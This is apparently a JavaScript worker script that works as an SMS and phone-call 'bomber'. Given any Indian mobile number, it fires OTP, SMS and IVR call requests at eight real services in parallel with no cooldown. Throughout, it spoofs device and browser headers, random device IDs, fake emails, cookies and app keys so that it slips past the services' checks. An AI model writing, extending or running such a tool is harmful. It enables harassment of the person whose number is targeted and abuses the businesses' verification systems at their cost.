// ========================
// Simple fetch wrapper (FlareGun removed)
// ========================
const fg = {
    fetch: (url, opts) => fetch(url, opts)
};

// ========================
// Helper: random string
// ========================
function randomString(len = 8) {
    const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
    let out = '';
    const buf = new Uint8Array(len);
    crypto.getRandomValues(buf);
    for (let i = 0; i < len; i++) out += chars[buf[i] % chars.length];
    return out;
}

// ========================
// Helper: random hex
// ========================
function randomHex(len = 16) {
    const chars = 'abcdef0123456789';
    let out = '';
    const buf = new Uint8Array(len);
    crypto.getRandomValues(buf);
    for (let i = 0; i < len; i++) out += chars[buf[i] % chars.length];
    return out;
}

// ========================
// Helper: random UUID v4
// ========================
function randomUUID() {
    return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
        const r = (crypto.getRandomValues(new Uint8Array(1))[0] % 16);
        const v = c === 'x' ? r : (r & 0x3 | 0x8);
        return v.toString(16);
    });
}

// ========================
// Helper: random request_id
// ========================
function randomRequestId() {
    return 'null' + Date.now() + Math.floor(Math.random() * 900 + 100);
}

// ========================
// Helper: random Hotstar ID
// ========================
function randomHotstarId() {
    return `${randomHex(6)}-${randomHex(6)}-${randomHex(6)}-${randomHex(6)}`;
}

// ========================
// Helper: random FCM token
// ========================
function randomFcmToken() {
    return 'engVAT6iTvu4Eu3KuCcpx7%3AAPA91b' + randomHex(120);
}

// ========================
// 1) MatePaisa
// ========================
async function sendMatePaisa(phone) {
    const clean = phone.replace(/\D/g, '');
    if (clean.length !== 10) throw new Error('10 digits required');

    return await fg.fetch('https://gaeood-refaces.desisplit.com/nhcxs/qkirtt/gmthhn/rjbwl', {
        method: 'POST',
        headers: {
            'user-agent': 'Dart/3.9 (dart:io)',
            'accept-encoding': 'gzip',
            'csvdklegslngcfietkzyw': 'fdafd5267582605c',
            'content-type': 'application/json',
            'oqvudsrubclnkbxqkqkf': '1',
            'xegotqrowslanqjbqnq': 'MatePaisa',
            'svmdfygmarquc': '941079135e3105516b8bae927b6c21b2',
            'charset': 'utf-8',
            'host': 'gaeood-refaces.desisplit.com',
            'qddvjvvmcpunrdqb': 'com.matepaisa.credit.loantransaction.loantracker',
            'sdvlwapniboft': '',
            'zhfhtdjokwefdamtpcn': 'f7b27fba-3bcc-48ad-9964-6e853374c735',
            'craloswbfujlvad': '1'
        },
        body: JSON.stringify({ bglRycyMysat: clean })
    });
}

// ========================
// 2) Velocity (New 2-step)
// ========================
async function sendVelocity(phone) {
    const clean = phone.replace(/\D/g, '');
    if (clean.length !== 10) throw new Error('10 digits required');

    const headers = {
        'x-auth-token': '3962c95eabf98f1213802891aefe17d0e758ad4e7848e81f68f33f60a808e4ce9def3ad90df49c54025ebf83d651e7bf2339b51a5905670276ff2745fb374268',
        'sec-ch-ua-platform': '"Windows"',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36',
        'sec-ch-ua': '"Not-A.Brand";v="99", "Google Chrome";v="157", "Chromium";v="157"',
        'content-type': 'application/json',
        'sec-ch-ua-mobile': '?0',
        'accept': '*/*',
        'origin': 'https://www.velocity.in',
        'sec-fetch-site': 'same-site',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        'referer': 'https://www.velocity.in/',
        'accept-encoding': 'gzip, deflate, br, zstd',
        'accept-language': 'en-GB,en-US;q=0.9,en;q=0.8,hi;q=0.7',
        'priority': 'u=1, i'
    };

    const registerRes = await fg.fetch('https://thor.velocity.in/api/public/applications/register', {
        method: 'POST',
        headers,
        body: JSON.stringify({
            marketplace_client_id: 'velocity',
            products: ['rbf'],
            utm_params: {},
            contact_data: {
                name: 'black devil',
                email: `${randomString(9)}@gmail.com`,
                phone: clean,
                contact_name: 'elon',
                business_nature: 'Direct to Consumer Brands',
                ecommerce_type: 'Healthcare and Supplements',
                website_link: 'www.velocity.in/apply/'
            }
        })
    });

    const registerText = await registerRes.text();
    let registerData;
    try { registerData = JSON.parse(registerText); } catch { registerData = registerText; }

    const resendRes = await fg.fetch(`https://thor.velocity.in/public/finance_applications/${clean}/resend_otp_call`, {
        method: 'POST',
        headers: {
            ...headers,
            'content-length': '0'
        }
    });

    const resendText = await resendRes.text();
    let resendData;
    try { resendData = JSON.parse(resendText); } catch { resendData = resendText; }

    return {
        register: { status: registerRes.status, response: registerData },
        resendOtpCall: { status: resendRes.status, response: resendData }
    };
}

// ========================
// 3) Beato (IVR OTP)
// ========================
async function sendBeato(phone) {
    const clean = phone.replace(/\D/g, '');
    if (clean.length !== 10) throw new Error('10 digits required');

    return await fg.fetch('https://api.beatoapp.com/v7/onboarding/generateotp', {
        method: 'POST',
        headers: {
            'host': 'api.beatoapp.com',
            'os': 'Android',
            'appname': 'beato',
            'appversion': '4.00.226-380',
            'key': 'ac5eab8c-8914-49bc-931c-c360144205ec',
            'devicemodel': 'Redmi 6Xiaomi9',
            'content-type': 'application/json; charset=utf-8',
            'accept-encoding': 'gzip',
            'user-agent': 'okhttp/5.3.2'
        },
        body: JSON.stringify({
            email: '',
            isdcode: '+91',
            otptype: 'ivr',
            phone: clean,
            resend: true
        })
    });
}

// ========================
// 4) KarzNiti
// ========================
async function sendKarzNiti(phone) {
    const clean = phone.replace(/\D/g, '');
    if (clean.length !== 10) throw new Error('10 digits required');

    return await fg.fetch('https://karznitiinterface.karyojana.com/oecm/hcihdx', {
        method: 'POST',
        headers: {
            'qzkehgfpacxckrsvdqphd': '8021d71b2a927dd8',
            'user-agent': 'Dart/3.9 (dart:io)',
            'accept-encoding': 'gzip',
            'content-type': 'application/json',
            'bhmigcvcfeksevo': 'app.loancompare.emicalc.creditbetter',
            'qboyqvegdbmdtpy': 'KarzNiti',
            'fchnitebabnkpto': '143a189f7ca5cb727d1e013a51cb741a',
            'wvzdfrtjjsvekenhsn': '',
            'charset': 'utf-8',
            'host': 'karznitiinterface.karyojana.com',
            'yvtyjgfsjbe': '1',
            'pothyefcbktwecri': '9d0f5264-64a8-44f9-b5ca-bb3b0771c355',
            'fhvkzjrqejxyjima': '1'
        },
        body: JSON.stringify({ uqooSlxcCzze: clean })
    });
}

// ========================
// 5) SmartCoin SMS → Auto Token → IVR
// ========================
async function sendSmartCoin(phone) {
    const clean = phone.replace(/\D/g, '');
    if (clean.length !== 10) throw new Error('10 digits required');

    const android_id      = randomHex(16);
    const app_instance_id = randomHex(32);
    const google_ad_id    = randomUUID();
    const fcm_token       = randomFcmToken();
    const reqIdSms        = randomRequestId();
    const reqIdIvr        = randomRequestId();

    // ==== STEP 1: SMS API ====
    const smsUrl = 'https://webapp.smartcoin.co.in/users/null/onboarding/phone_number/submit'
        + `?name=null&device_id=null&android_id=${android_id}`
        + `&rooted=1&locale=en&app_instance_id=${app_instance_id}`
        + `&google_ad_id=${google_ad_id}&app_store_key=google_play_store`
        + `&fcm_token=${fcm_token}&fb_ref=null&utm_source=client_unknown`
        + `&utm_campaign=client_unknown&app_version=658&id_token=null`;

    const smsHeaders = {
        'checksum': 'H9jrQUwDi84VqF7G47U0jA==',
        'request_id': reqIdSms,
        'user_platform': 'ANDROID',
        'Content-Type': 'application/json; charset=utf-8',
        'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 9; Redmi 6 MIUI/V11.0.5.0.PCGMIXM)',
        'Host': 'webapp.smartcoin.co.in',
        'Connection': 'Keep-Alive',
        'Accept-Encoding': 'gzip'
    };

    const smsRes = await fg.fetch(smsUrl, {
        method: 'POST',
        headers: smsHeaders,
        body: JSON.stringify({
            'null': 'true',
            'enter_phone_number': clean
        })
    });

    const smsText = await smsRes.text();

    // Extract token
    let token = null;
    let m = smsText.match(/phone_number\/([A-Za-z0-9._\-]+)/i);
    if (m) token = m[1];

    if (!token) {
        m = smsText.match(/phone_number\\\/([A-Za-z0-9._\-]+)/i);
        if (m) token = m[1];
    }

    if (!token) {
        try {
            const json = JSON.parse(smsText);
            token = deepFindPhoneToken(json);
        } catch { /* ignore */ }
    }

    if (!token) {
        return {
            sms: { status: smsRes.status, response: smsText },
            ivr: { skipped: true, reason: 'no token found' },
            token: null
        };
    }

    // ==== STEP 2: IVR API ====
    const ivrUrl = 'https://webapp.smartcoin.co.in/users/null/otpVerification/requestOtp/REGISTRATION/IVR'
        + `?phoneNumber=${encodeURIComponent(token)}`
        + `&isRetry=true&name=null&device_id=null&android_id=${android_id}`
        + `&rooted=1&locale=en&app_instance_id=${app_instance_id}`
        + `&google_ad_id=${google_ad_id}&app_store_key=google_play_store`
        + `&fcm_token=${fcm_token}&fb_ref=null&utm_source=client_unknown`
        + `&utm_campaign=client_unknown&app_version=658&id_token=null`
        + `&phone_number=${encodeURIComponent(token)}`;

    const ivrHeaders = {
        'checksum': 'u3jFsFNyLe/9rUsRUOGWow==',
        'request_id': reqIdIvr,
        'user_platform': 'ANDROID',
        'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 9; Redmi 6 MIUI/V11.0.5.0.PCGMIXM)',
        'Host': 'webapp.smartcoin.co.in',
        'Connection': 'Keep-Alive',
        'Accept-Encoding': 'gzip'
    };

    const ivrRes = await fg.fetch(ivrUrl, {
        method: 'GET',
        headers: ivrHeaders
    });
    const ivrText = await ivrRes.text();

    return {
        sms: { status: smsRes.status, response: smsText },
        token: token,
        ivr: { status: ivrRes.status, response: ivrText }
    };
}

// ========================
// Helper: deep find phone token
// ========================
function deepFindPhoneToken(obj) {
    if (typeof obj === 'string') {
        let m = obj.match(/phone_number\/([A-Za-z0-9._\-]+)/i);
        if (m) return m[1];
        m = obj.match(/phone_number\\\/([A-Za-z0-9._\-]+)/i);
        if (m) return m[1];
        return null;
    }
    if (obj && typeof obj === 'object') {
        for (const k in obj) {
            const found = deepFindPhoneToken(obj[k]);
            if (found) return found;
        }
    }
    return null;
}

// ========================
// Helper: extract UID from LeapScholar response
// ========================
function extractLeapUid(data, rawText) {
    if (data && typeof data === 'object') {
        const candidates = [
            data.uid,
            data.uuid,
            data.id,
            data.request_id,
            data.otp_id,
            data.data?.uid,
            data.data?.uuid,
            data.data?.id,
            data.data?.request_id,
            data.data?.otp_id
        ];
        for (const c of candidates) {
            if (typeof c === 'string' && c.trim()) return c.trim();
        }
    }
    const uuidMatch = String(rawText || '').match(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/i);
    return uuidMatch ? uuidMatch[0] : null;
}

// ========================
// 6) Hotstar OTP
// ========================
async function sendHotstar(phone) {
    const clean = phone.replace(/\D/g, '');
    if (clean.length !== 10) throw new Error('10 digits required');

    const hsRequestId = randomHotstarId();
    const hsDeviceId  = randomHotstarId();

    const url = 'https://www.hotstar.com/api/internal/bff/v2/pages/1/spaces/1/widgets/8?action=resendOtp';

    const headers = {
        'User-Agent': 'Mozilla/5.0 (Linux; Android 13; RMX3081 Build/RKQ1.211119.001) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/154.0.8037.101 Mobile Safari/537.36',
        'Accept': 'application/json, text/plain, */*',
        'Accept-Encoding': 'gzip, deflate, br, zstd',
        'Content-Type': 'application/json',
        'x-request-id': hsRequestId,
        'sec-ch-ua-platform': '"Android"',
        'x-hs-client': 'platform:mweb;app_version:26.09.23.0;browser:Chrome;schema_version:0.0.1797;os:Android;os_version:13;browser_version:4;network_data:4g',
        'sec-ch-ua': '"Chromium";v="154", "Android WebView";v="154", "Not A(Brand";v="99"',
        'sec-ch-ua-mobile': '?1',
        'x-hs-platform': 'mweb',
        'x-country-code': 'in',
        'x-hs-accept-language': 'eng',
        'x-hs-device-id': hsDeviceId,
        'x-hs-app': '260923000',
        'x-hs-request-id': hsRequestId,
        'x-hs-is-retry': 'false',
        'accept-language': 'eng',
        'x-hs-retry-count': '0',
        'origin': 'https://www.hotstar.com',
        'x-requested-with': 'pure.lite.browser',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        'referer': 'https://www.hotstar.com/in/onboarding?ref=%2Fin',
        'priority': 'u=1, i',
        'Cookie': `geo=IN,MP,BHOPAL,23.27,77.40,45609; X-Akamai-Device=mweb; SELECTED__LANGUAGE=eng; deviceId=${hsDeviceId}; appLaunchCounter=3; userCountryCode=in`
    };

    const body = JSON.stringify({
        body: {
            '@type': 'type.googleapis.com/feature.login.InitiatePhoneLoginRequest',
            phone_number: clean,
            initiate_by: 1,
            recaptcha_token: '',
            source: 0
        }
    });

    return await fg.fetch(url, {
        method: 'POST',
        headers,
        body
    });
}

// ========================
// 7) Brant OTP
// ========================
async function sendBrant(phone) {
    const clean = phone.replace(/\D/g, '');
    if (clean.length !== 10) throw new Error('10 digits required');

    return await fg.fetch('https://www.brant.co.in/api/send-otp', {
        method: 'POST',
        headers: {
            'host': 'www.brant.co.in',
            'sec-ch-ua-platform': '"Android"',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36',
            'sec-ch-ua': '"Not-A.Brand";v="99", "Android WebView";v="157", "Chromium";v="157"',
            'content-type': 'application/json',
            'sec-ch-ua-mobile': '?1',
            'accept': '*/*',
            'origin': 'https://www.brant.co.in',
            'x-requested-with': 'mark.via.gp',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-mode': 'cors',
            'sec-fetch-dest': 'empty',
            'referer': 'https://www.brant.co.in/?utm_source=chatgpt.com',
            'accept-encoding': 'gzip, deflate, br, zstd',
            'accept-language': 'en-GB,en-US;q=0.9,en;q=0.8',
            'priority': 'u=1, i'
        },
        body: JSON.stringify({
            phoneNumber: `+91${clean}`
        })
    });
}

// ========================
// 8) LeapScholar SMS → UID → IVR
// ========================
async function sendLeapScholar(phone) {
    const clean = phone.replace(/\D/g, '');
    if (clean.length !== 10) throw new Error('10 digits required');

    const baseHeaders = {
        'sec-ch-ua-platform': '"Windows"',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0',
        'accept': 'application/json, text/plain, */*',
        'sec-ch-ua': '"Chromium";v="158", "Not.A/Brand";v="24", "Microsoft Edge";v="158"',
        'content-type': 'application/x-www-form-urlencoded',
        'content-length': '0',
        'sec-ch-ua-mobile': '?0',
        'origin': 'https://leapscholar.com',
        'sec-fetch-site': 'same-origin',
        'sec-fetch-mode': 'cors',
        'sec-fetch-dest': 'empty',
        'referer': 'https://leapscholar.com/login',
        'accept-encoding': 'gzip, deflate, br, zstd',
        'accept-language': 'en-US,en;q=0.9,en-IN;q=0.8',
        'cookie': 'refererUrl=https%3A%2F%2Fwww.bing.com%2F; referrer_id=undefined; _clck=1bfxsgc%5E2%5Egbf%5E0%5E2519; rl_anonymous_id=RS_ENC_v3_ImQzZTVjODRhLWYyZDAtNGU2ZS1iNmMwLTNjYTZlYjU4ZTZhNiI%3D; rl_page_init_referrer=RS_ENC_v3_Imh0dHBzOi8vd3d3LmJpbmcuY29tLyI%3D; rl_page_init_referring_domain=RS_ENC_v3_Ind3dy5iaW5nLmNvbSI%3D; _ga=GA1.1.290618457.1795534339; _fbp=fb.1.1795534484598.732509256928255071; _ga_WYK02Y98MM=GS2.1.s1795534338$o1$g1$t1795534539$j54$l0$h0; _uetsid=3f42ab50e81c11f19bbaa12d6f8916d5; _uetvid=3f42eb40e81c11f184f5b1c1673fc35c; _gcl_au=1.1.1993509440.1795534339.-.-.1795534339.24583714.1795534340.1795534540; _ga_HLYTS7NY7P=GS2.1.s1795534344$o1$g1$t1795534541$j53$l0$h0; _clsk=tjr8x1%5E1795534544630%5E2%5E1%5Eu.clarity.ms%2Fcollect; rl_session=RS_ENC_v3_eyJhdXRvVHJhY2siOnRydWUsInRpbWVvdXQiOjE4MDAwMDAsImV4cGlyZXNBdCI6MTc5NTUzNjM1ODg2NywiaWQiOjE3OTU1MzQzMzMzMTcsInNlc3Npb25TdGFydCI6ZmFsc2V9',
        'priority': 'u=1, i'
    };

    // Step 1: Generate SMS OTP
    const smsUrl = `https://leapscholar.com/api/auth?path=otp/generate/leap_scholar/%2B91${clean}/&nocache=${Date.now()}&isWebRequest=true&whatsappConsent=true&country_code=INDIA`;
    const smsRes = await fg.fetch(smsUrl, {
        method: 'POST',
        headers: baseHeaders
    });

    const smsText = await smsRes.text();
    let smsData;
    try { smsData = JSON.parse(smsText); } catch { smsData = smsText; }

    const uid = extractLeapUid(smsData, smsText);
    if (!uid) {
        return {
            sms: { status: smsRes.status, response: smsData },
            uid: null,
            ivr: { skipped: true, reason: 'no uid found' }
        };
    }

    // Step 2: Trigger IVR using extracted UID
    const ivrUrl = `https://leapscholar.com/api/auth?path=otp/ivr/leap_scholar/${encodeURIComponent(uid)}&nocache=${Date.now()}&isWebRequest=true&whatsappConsent=true&country_code=INDIA`;
    const ivrRes = await fg.fetch(ivrUrl, {
        method: 'POST',
        headers: baseHeaders
    });

    const ivrText = await ivrRes.text();
    let ivrData;
    try { ivrData = JSON.parse(ivrText); } catch { ivrData = ivrText; }

    return {
        sms: { status: smsRes.status, response: smsData },
        uid,
        ivr: { status: ivrRes.status, response: ivrData }
    };
}

// ========================
// Safe wrapper
// ========================
async function safe(name, fn, phone) {
    try {
        const r = await fn(phone);

        if (r && r.sms && r.ivr) {
            return { name, success: r.sms.status >= 200 && r.sms.status < 300, ...r };
        }

        if (r && r.register) {
            return { name, success: r.register.status >= 200 && r.register.status < 300, ...r };
        }

        const text = await r.text();
        let data;
        try { data = JSON.parse(text); } catch { data = text; }

        return { name, success: r.status >= 200 && r.status < 300, status: r.status, response: data };
    } catch (e) {
        return { name, success: false, error: e.message };
    }
}

// ========================
// Worker Entry (NO KV)
// ========================
export default {
    async fetch(request, env) {
        const url = new URL(request.url);
        const mobile = url.searchParams.get('mobile');

        if (!mobile) {
            return new Response(JSON.stringify({ error: 'Missing ?mobile' }), {
                status: 400, headers: { 'Content-Type': 'application/json' }
            });
        }

        const clean = mobile.replace(/\D/g, '');
        if (clean.length !== 10) {
            return new Response(JSON.stringify({ error: 'Mobile must be exactly 10 digits' }), {
                status: 400, headers: { 'Content-Type': 'application/json' }
            });
        }

        // 🔥 8 APIs parallel — no cooldown
        const results = await Promise.all([
            safe('matepaisa', sendMatePaisa, clean),
            safe('velocity', sendVelocity, clean),
            safe('beato', sendBeato, clean),
            safe('karzniti', sendKarzNiti, clean),
            safe('smartcoin', sendSmartCoin, clean),
            safe('hotstar', sendHotstar, clean),
            safe('brant', sendBrant, clean),
            safe('leapscholar', sendLeapScholar, clean)
        ]);

        const successCount = results.filter(r => r.success).length;

        return new Response(JSON.stringify({
            mobile: clean,
            total: results.length,
            success: successCount,
            failed: results.length - successCount,
            results
        }, null, 2), {
            status: 200, headers: { 'Content-Type': 'application/json' }
        });
    }
};
